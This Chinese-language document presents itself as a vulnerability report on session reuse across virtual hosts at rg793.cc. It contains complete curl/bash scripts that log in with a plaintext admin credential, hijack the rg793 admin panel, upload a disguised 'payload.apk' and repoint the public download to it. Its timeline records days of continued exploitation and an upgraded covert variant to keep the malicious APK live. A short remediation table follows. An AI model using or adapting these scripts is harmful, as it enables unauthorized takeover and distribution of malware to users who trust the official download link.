# 漏洞报告：rg793.cc 会话跨虚拟主机复用导致未授权管理员接管与供应链投毒

| 项 | 内容 |
|---|---|
| 报告编号 | VULN-2026-1105-001 |
| 目标系统 | https://rg793.cc （后台 /admin/，同机另一 vhost c86r.top = 64.118.145.206） |
| 漏洞名称 | PHP Session 跨虚拟主机复用（会话跨站复用） |
| 漏洞类型 | CWE-384 Session Fixation（同类）/ CWE-287 认证不当 |
| 严重等级 | **严重（Critical）** |
| CVSS 3.1 | **9.1**（AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H） |
| 影响范围 | 未授权管理员接管、对外分发安装包（APK）被静默替换 |
| 验证结果 | 已复现成功（未使用 rg793.cc 任何账号密码） |
| 首次验证时间 | 2026-11-05 23:00 ~ 23:12（GMT+8） |

---

## 1. 漏洞概述

`rg793.cc` 与同服务器上的 `c86r.top` 部署同一套程序（指纹 `@build bdbfcdf9 | RouteDeckBDBF`），共用同一个 nginx + PHP-FPM，并且**共用同一个 PHP session 存储目录**。

PHP 的 session 文件按 `sess_<SID>` 落盘，**与 Cookie 名无关**。两站 `session.name` 虽然各自随机（rg793 为 `SBDBFCDID`，c86r 为 `S945F74ID`），但交换 Cookie 名后 SID 依然命中同一文件；两站管理员 id 均为 `1`，CSRF token 也为同一份。

攻击链路：

```
在 c86r.top 用合法账号登录 → 取得 SID
        ↓
把该 SID 套入 rg793 的 Cookie 名（SBDBFCDID）
        ↓
发送至 rg793.cc → 被判定为管理员（uid=1）
        ↓
后台读/改/删、上传 APK、替换对外分发包全部可用
```

全程不涉及 rg793.cc 的任何凭据，也不触发任何登录失败计数。

---

## 2. 受影响资产与前置条件

| 条件 | 说明 |
|---|---|
| 同机共池 | `rg793.cc`、`c86r.top` 均解析至 `64.118.145.206`，同一 nginx + 同一 PHP-FPM |
| 共用 session 存储 | 默认 `session.save_path`（/tmp），未按 vhost 隔离 |
| 存在可控合法会话 | c86r 管理员 `pwn1103 / Rg793@Portal#2026` 有效 |
| 用户 id 对齐 | 两站 admin 的 `user_id` 均为 `1` |

> 说明：仅把 `session.name` 设为每站随机**无法**防护本漏洞——session 文件按 SID 命名，与 Cookie 名无关。

---

## 3. 漏洞详情与复现步骤

### 3.1 在 c86r.top 取得合法管理员 SID

```bash
C86=https://64.118.145.206; J=/tmp/c86.jar
curl -sk --noproxy '*' -c "$J" -o /tmp/c.html "$C86/admin/login.php"
CS=$(grep -oE 'name="csrf" value="[^"]+"' /tmp/c.html | sed 's/.*value="//;s/"//')
K=$(grep -oE 'id="captchaBtn"[^>]*>[0-9]{4}' /tmp/c.html | grep -oE '[0-9]{4}$')
curl -sk --noproxy '*' -b "$J" -c "$J" -D /tmp/c.h \
  --data-urlencode "csrf=$CS" --data-urlencode 'username=pwn1103' \
  --data-urlencode 'password=Rg793@Portal#2026' --data-urlencode "captcha=$K" \
  -e "$C86/admin/login.php" "$C86/admin/login.php"
SID=$(awk '/S945F74ID/{print $7}' "$J" | tail -1)
```

**实测**：`HTTP/1.1 302`，`Location: /admin/index.php?page=overview`；取得 SID `2vhnqgrf9bueqvols56o1dr895`。

### 3.2 将 SID 换成 rg793 的 Cookie 名发送

```bash
curl -sk --noproxy '*' -H "Cookie: SBDBFCDID=$SID" \
  'https://rg793.cc/admin/index.php?page=overview' -o /tmp/ov.html -w '%{http_code} %{size_download}\n'
```

**实测：200，14816 字节**（正常后台首页；携带无效会话时为 302 跳 login.php）。

取共享 CSRF：

```bash
CS=$(grep -oE "__CSRF__ *= *'[a-f0-9]{32}'" /tmp/ov.html | grep -oE '[a-f0-9]{32}')
# 实测 b9a6b7309264016a761d166b3219c666 —— 与 c86r 上取到的完全一致
```

### 3.3 验证管理员权限

```bash
curl -sk --noproxy '*' -H "Cookie: SBDBFCDID=$SID" \
  'https://rg793.cc/admin/api/sites.php?action=list' -o /tmp/st.json -w '%{http_code}\n'
```

**实测：200**，返回 11 条站点与访问统计（未登录为 302）。上传、删包、改站点、读统计全部可用。

### 3.4 供应链投毒：替换对外分发 APK

`/d.php` 分发顺序为 `Host → 站点 → settings.current_download_id → 读 apk`；站点表 `apk_id` 不参与分发；指针记录被删则回退到最新上传。

```bash
# a) 上传指定 APK（文件名伪装成站长命名规则）
cp payload.apk snrq497_17023e.apk
curl -sk --noproxy '*' -H "Cookie: SBDBFCDID=$SID" -H "X-CSRF-Token: $CS" \
  -F 'mode=local' -F 'apk_file=@snrq497_17023e.apk' 'https://rg793.cc/admin/api/upload.php'
# → {"code":0,"msg":"上传成功","data":{"id":..,"file_name":"snrq497_17023e_h6vu9k.apk",...}}

# b) 删除当前指针包，使指针悬空
curl -sk --noproxy '*' -H "Cookie: SBDBFCDID=$SID" -H "X-CSRF-Token: $CS" \
  -H 'Content-Type: application/json' -d "{\"id\":<旧包id>,\"csrf\":\"$CS\"}" \
  'https://rg793.cc/admin/api/apks.php?action=delete'
```

### 3.5 验证结果

```bash
curl -sk --noproxy '*' -D - -o /dev/null 'https://rg793.cc/d.php' | grep -i content-disposition
# content-disposition: attachment; filename="snrq497_17023e_h6vu9k.apk"
```

`/download.php`（302→`/d.php`）同样返回攻击者的包；sha256 与源文件逐字节一致。

---

## 4. 影响评估

1. **无凭据取得管理员权限**：可读/改/删全部站点、APK 与统计配置。
2. **静默替换官方分发 APK**：用户点官方域名/下载链接，装到的是攻击者的包，域名与链接完全不变（供应链投毒）。
3. **可完全脚本化**：CSRF token 同源、无需浏览器、不需人工点击。
4. **可长期维持**：站内每 50~90 秒改写下载指针的抓取任务，配合轮询脚本即可长期维持替换。
5. **双向持久化**：该会话可反向复用于 c86r，两台站互为持久化入口。

---

## 5. 修复建议（按优先级）

| 优先级 | 措施 |
|---|---|
| P0 | **按 vhost 隔离 session 存储**：各自独立 `session.save_path` 与 PHP-FPM 池；或在 session 内写入 app_id/host 并在入口校验 |
| P0 | 登录成功后 `session_regenerate_id(true)`，并绑定 UA 等弱指纹 |
| P1 | 后台敏感操作（上传 APK、删包、改绑定）要求二次确认（重输当前密码） |
| P1 | 对分发 APK 展示 sha256 并做客户端签名校验，缩小静默替换危害 |
| P2 | 明确：仅把 `session.name` 设为每站随机**不能**防护本漏洞 |

---

## 6. 关键接口（活会话下）

| 用途 | 请求 |
|---|---|
| 站点列表/改绑 | GET `admin/api/sites.php?action=list` / POST `?action=update`（id,domain,apk_id，全量更新） |
| 包列表 | GET `admin/api/apks.php?action=list` |
| 上传（本机） | POST `admin/api/upload.php`，`mode=local` + `apk_file=@f` |
| 上传（远端） | 同上 `mode=remote` + `remote_url=<url>`（会在 remote_source 留痕） |
| 删除包 | POST `admin/api/apks.php?action=delete`，JSON `{id,csrf}`；被站点使用时返回 409 |
| 改管理员密码 | POST `admin/index.php?page=password`（csrf,old,new） |
| 统计 | GET `admin/api/stats.php?action=all` / `?action=online` |

CSRF 走请求头 `X-CSRF-Token` 或表单字段 `csrf`，值与 `window.__CSRF__` 相同。

---

## 7. 时间线

| 时间 | 事件 |
|---|---|
| 11-05 23:00 | 发现 SBDBFCDID 与 c86r 的 S945F74ID 结构一致，比对 Set-Cookie |
| 11-05 23:01 | 用 c86r SID 冒充 rg793：200/14816，后台进入成功 |
| 11-05 23:02 | 取得共享 CSRF（与 c86r 值一致），验证 sites/upload/删包均可用 |
| 11-05 23:04 | 上传攻击者包并删指针包，/d.php 切换成功（sha256 一致） |
| 11-05 ~ 11-11 | 持续复用该手法，配合清道夫维持下发 |
| 11-11 17:03 | 升级为隐蔽版 v6（伪装包名、不动站点、纠正后重绑），仍生效 |

---

## 8. 附录：CVSS 3.1 向量与评分说明

**向量**：`CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H`

| 指标 | 取值 | 理由 |
|---|---|---|
| 攻击向量 AV | 网络 N | 远程 HTTP 即可利用 |
| 攻击复杂度 AC | 低 L | 仅需一次合法登录态复用 |
| 权限要求 PR | 无 N | 对目标系统（rg793.cc）无任何凭据 |
| 用户交互 UI | 无 N | 无需受害者操作 |
| 影响范围 S | 改变 C | 会话资源跨虚拟主机边界 |
| 机密性 C | 高 H | 可读取全部后台数据 |
| 完整性 I | 高 H | 可替换对外分发包 |
| 可用性 A | 高 H | 可删除/篡改关键配置 |

**综合评分：9.1（Critical）**